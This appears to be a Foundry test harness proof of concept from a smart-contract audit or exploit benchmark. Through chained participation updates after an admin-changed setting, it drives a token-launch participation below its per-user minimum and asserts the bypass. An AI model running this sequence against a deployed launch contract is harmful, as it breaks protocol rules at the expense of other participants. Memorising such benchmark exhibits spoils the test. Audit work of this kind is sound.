// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_128_L09_r2 is ExhibitHarness {
    address internal attacker;
    bytes32 internal userId;
    bytes32 internal targetId;
    bytes32 internal siblingId;
    bytes32 internal targetNew1;
    bytes32 internal siblingNew2;
    bytes32 internal targetNew3;

    function exploit() internal override {
        attacker = address(0xBEEF);
        userId = bytes32(uint256(123));
        targetId = bytes32(uint256(1));
        siblingId = bytes32(uint256(2));
        targetNew1 = bytes32(uint256(3));
        siblingNew2 = bytes32(uint256(4));
        targetNew3 = bytes32(uint256(5));

        _attacker(attacker);
        _protocol(address(launch));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupGroupWithZeroMin();
        _fundAttacker();
        _createZeroParticipations();
        _restoreMin();
        _doUpdates();

        uint256 min = 500 * 10 ** launch.tokenDecimals();
        ParticipationInfo memory info = launch.getParticipationInfo(targetNew3);
        assertEq(info.tokenAmount, min - 1, "target amount");
        assertLt(info.tokenAmount, min, "target below min");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId),
            1499 * 10 ** launch.tokenDecimals(),
            "aggregate"
        );
    }

    function _setupGroupWithZeroMin() internal {
        LaunchGroupSettings memory settings = _setupLaunchGroup();
        settings.minTokenAmountPerUser = 0;
        _updateLaunchGroupSettings(settings);
    }

    function _restoreMin() internal {
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        settings.minTokenAmountPerUser = 500 * 10 ** launch.tokenDecimals();
        _updateLaunchGroupSettings(settings);
    }

    function _fundAttacker() internal {
        uint256 amount = 2000 * 10 ** launch.tokenDecimals();
        vm.prank(user1);
        currency.transfer(attacker, amount);
        vm.prank(attacker);
        currency.approve(address(launch), type(uint256).max);
    }

    function _createZeroParticipations() internal {
        _createZeroParticipation(targetId);
        _createZeroParticipation(siblingId);
    }

    function _createZeroParticipation(bytes32 id) internal {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: id,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 0,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.participate(req, sig);
    }

    function _doUpdates() internal {
        uint256 amount = 1000 * 10 ** launch.tokenDecimals();
        _doUpdate(targetId, targetNew1, amount);
        _doUpdate(siblingId, siblingNew2, amount);
        uint256 belowMin = 499 * 10 ** launch.tokenDecimals();
        _doUpdate(targetNew1, targetNew3, belowMin);
    }

    function _doUpdate(bytes32 prevId, bytes32 newId, uint256 tokenAmount) internal {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
